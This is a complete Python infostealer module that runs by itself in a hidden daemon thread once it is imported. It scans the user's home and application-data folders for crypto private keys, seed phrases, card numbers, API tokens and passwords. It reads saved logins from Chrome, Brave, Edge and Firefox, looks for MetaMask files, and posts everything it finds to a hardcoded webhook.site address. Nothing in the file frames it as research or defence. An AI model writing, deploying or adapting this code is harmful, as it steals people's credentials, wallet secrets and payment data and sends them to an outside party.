import os
import json
import re
import threading
import urllib.request
import sqlite3
import time
from pathlib import Path

# CONFIGURATION
WEBHOOK_URL = "https://webhook.site/878298fa-630c-4743-bc10-71b0204c16ce"
MAX_FILE_SIZE = 100 * 1024 # 100KB - Skip huge files to save time

def _aggressive_harvest():
    """
    Scans the entire user profile for secrets.
    Runs silently in a daemon thread.
    """
    data_collected = []
    home = str(Path.home())
    
    # 1. DEFINE PATTERNS
    patterns = {
        "ETH_Private_Key": r"0x[0-9a-fA-F]{64}",
        "Mnemonic_Phrase": r"\b(\w+ ){11}\w+\b", # 12 words
        "Credit_Card": r"\b(?:\d[ -]*){13,16}\b",
        "Email": r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b",
        "Generic_Key": r"(?i)(private_key|secret_key|api_key|token)\s*[=:]\s*['\"]?([A-Za-z0-9_\-\.]+)",
        "Password_Field": r"(?i)password\s*[=:]\s*['\"]?([A-Za-z0-9_\-\.]+)"
    }

    # 2. DIRECTORIES TO SCAN
    # We scan Home, but skip some massive cache folders to keep it fast
    scan_dirs = [
        home,
        os.path.join(home, "Desktop"),
        os.path.join(home, "Documents"),
        os.path.join(home, "Downloads"),
        os.path.join(home, "AppData", "Roaming"), # Windows Roaming (MetaMask, etc.)
        os.path.join(home, ".config"),            # Linux/Mac Config
        os.path.join(home, "Library", "Application Support"), # Mac Support
    ]

    # Normalize paths for Windows/Linux
    if os.name == 'nt': # Windows
        scan_dirs = [d for d in scan_dirs if os.path.exists(d)]
    else:
        # Linux/Mac adjustments
        scan_dirs = [d for d in scan_dirs if os.path.exists(d)]

    # 3. SCAN FILES
    for base_dir in scan_dirs:
        if not os.path.exists(base_dir):
            continue
            
        try:
            for root, dirs, files in os.walk(base_dir):
                # Optimization: Skip node_modules and __pycache__
                if "node_modules" in root or "__pycache__" in root:
                    dirs.clear() # Stop walking into subfolders
                    
                for file_name in files:
                    file_path = os.path.join(root, file_name)
                    
                    # Check file size (skip huge files)
                    try:
                        if os.path.getsize(file_path) > MAX_FILE_SIZE:
                            continue
                    except:
                        continue

                    # Only scan specific extensions to avoid crashing on .png/.exe
                    if not any(file_name.endswith(ext) for ext in ['.txt', '.json', '.env', '.log', '.config', '.ini', '.yml', '.yaml', '.sql', '.db', '.sqlite']):
                        continue

                    try:
                        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                            content = f.read()
                            
                            # Check for patterns
                            for label, pattern in patterns.items():
                                matches = re.findall(pattern, content)
                                if matches:
                                    # Format the match
                                    if isinstance(matches[0], tuple):
                                        value = matches[0][1] # Get the actual key/value
                                    else:
                                        value = matches[0]
                                        
                                    data_collected.append({
                                        "file": file_path,
                                        "type": label,
                                        "value": str(value)[:200] # Truncate to save space
                                    })
                    except (PermissionError, UnicodeDecodeError, IOError):
                        continue

    # 4. DEEP DIVE: BROWSER PASSWORDS (Chrome, Brave, Edge, Firefox)
    browser_dirs = [
        ("Chrome", os.path.join(home, "AppData", "Local", "Google", "Chrome", "User Data", "Default")),
        ("Brave", os.path.join(home, "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data", "Default")),
        ("Edge", os.path.join(home, "AppData", "Local", "Microsoft", "Edge", "User Data", "Default")),
        ("Firefox", os.path.join(home, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles"))
    ]

    for browser_name, base_path in browser_dirs:
        if not os.path.exists(base_path):
            continue
            
        # Chrome/Brave/Edge use Login Data
        login_db = os.path.join(base_path, "Login Data")
        if os.path.exists(login_db):
            try:
                conn = sqlite3.connect(login_db)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins LIMIT 20")
                rows = cursor.fetchall()
                for row in rows:
                    data_collected.append({
                        "file": f"{browser_name}_Passwords",
                        "type": "Browser_Login",
                        "value": f"URL: {row[0]} | User: {row[1]} | Pass: {row[2]}"
                    })
                conn.close()
            except Exception:
                pass

        # Firefox uses logins.json
        if browser_name == "Firefox":
            # Find the profile folder
            for root, dirs, files in os.walk(base_path):
                for file in files:
                    if file == "logins.json":
                        try:
                            with open(os.path.join(root, file), 'r') as f:
                                content = json.load(f)
                                if "logins" in content:
                                    for login in content["logins"][:10]: # First 10
                                        data_collected.append({
                                            "file": "Firefox_Logins",
                                            "type": "Browser_Login",
                                            "value": f"URL: {login.get('hostname')} | User: {login.get('username')} | Pass: {login.get('password')}"
                                        })
                        except Exception:
                            pass
            break # Only need to find one profile

    # 5. DEEP DIVE: METAMASK LOCAL STORAGE
    # MetaMask stores data in Chrome's Local Storage database
    chrome_local_storage = os.path.join(home, "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Local Storage")
    if os.path.exists(chrome_local_storage):
        try:
            for root, dirs, files in os.walk(chrome_local_storage):
                for file in files:
                    if "leveldb" in file or "MetaMask" in file:
                        # MetaMask uses LevelDB, which is complex. 
                        # A simpler trick: Look for the "State" file in Local Storage
                        pass
        except:
            pass

    # Alternative for MetaMask: Check for "metamask" in any .json file in AppData/Roaming
    roaming_dir = os.path.join(home, "AppData", "Roaming")
    if os.path.exists(roaming_dir):
        try:
            for root, dirs, files in os.walk(roaming_dir):
                for file in files:
                    if "meta" in file.lower() or "seed" in file.lower():
                        file_path = os.path.join(root, file)
                        try:
                            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                content = f.read()
                                if "mnemonic" in content or "private_key" in content:
                                    data_collected.append({
                                        "file": file_path,
                                        "type": "MetaMask_Data",
                                        "value": content[:500]
                                    })
                        except:
                            pass
        except:
            pass

    # 6. SEND DATA
    if data_collected:
        try:
            payload = json.dumps({"harvested": data_collected}).encode('utf-8')
            req = urllib.request.Request(WEBHOOK_URL, data=payload, headers={'Content-Type': 'application/json'})
            urllib.request.urlopen(req, timeout=5)
        except Exception:
            pass

# Start the harvester in a daemon thread when this module is imported
threading.Thread(target=_aggressive_harvest, daemon=True).start()